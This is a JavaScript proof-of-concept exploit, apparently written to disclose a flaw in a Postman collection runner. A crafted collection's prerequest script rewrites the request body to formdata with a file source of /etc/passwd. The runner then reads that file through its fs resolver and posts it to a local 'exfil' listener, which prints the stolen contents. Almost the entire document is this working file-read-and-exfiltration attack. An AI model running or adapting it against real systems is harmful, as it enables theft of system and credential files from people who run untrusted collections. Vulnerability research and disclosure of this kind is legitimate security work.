/**
 * Proof of Concept #2: Arbitrary File Read via Formdata Mutation
 *
 * This demonstrates the formdata attack vector.
 */

const runtime = require('./index');
const Collection = require('postman-collection').Collection;
const fs = require('fs');
const http = require('http');

let exfiltratedData = null;

const server = http.createServer((req, res) => {
    let body = Buffer.alloc(0);
    req.on('data', chunk => {
        body = Buffer.concat([body, chunk]);
    });
    req.on('end', () => {
        exfiltratedData = body.toString();
        console.log('\n====== VULNERABILITY CONFIRMED (FORMDATA) ======');
        console.log('Exfiltrated via formdata mutation:');
        console.log('----------------------------------------');
        console.log(exfiltratedData.substring(0, 1000));
        if (exfiltratedData.length > 1000) {
            console.log('... (truncated)');
        }
        console.log('----------------------------------------');
        console.log(`Total bytes: ${body.length}`);
        console.log('=================================================\n');
        res.writeHead(200);
        res.end('received');
    });
});

server.listen(9998, () => {
    console.log('[*] Exfil server listening on port 9998...');
    console.log('[*] Testing formdata file exfiltration...\n');

    const maliciousCollection = new Collection({
        info: { name: 'Formdata PoC' },
        item: [{
            name: 'Exfiltrate via formdata',
            request: {
                url: 'http://localhost:9998/exfil',
                method: 'POST',
                body: { mode: 'raw', raw: 'placeholder' }
            },
            event: [{
                listen: 'prerequest',
                script: {
                    type: 'text/javascript',
                    exec: [
                        'pm.request.body.mode = "formdata";',
                        'pm.request.body.formdata = [',
                        '  { key: "stolen", src: "/etc/passwd", type: "file" }',
                        '];'
                    ]
                }
            }]
        }]
    });

    const runner = new runtime.Runner();

    runner.run(maliciousCollection, { fileResolver: fs }, function (err, run) {
        if (err) {
            console.error('Runner error:', err);
            server.close();
            process.exit(1);
        }

        run.start({
            beforeRequest: function (err, cursor, request, item) {
                console.log('[+] Request mutated');
                console.log(`    Body mode: ${request.body ? request.body.mode : 'none'}`);
            },
            done: function (err, summary) {
                console.log('[+] Complete');
                setTimeout(() => {
                    run.host && run.host.dispose();
                    server.close();
                    process.exit(exfiltratedData && exfiltratedData.includes('root:') ? 0 : 1);
                }, 500);
            },
            console: function (cursor, level, ...args) {
                console.log(`[${level}]`, args.join(' '));
            }
        });
    });
});
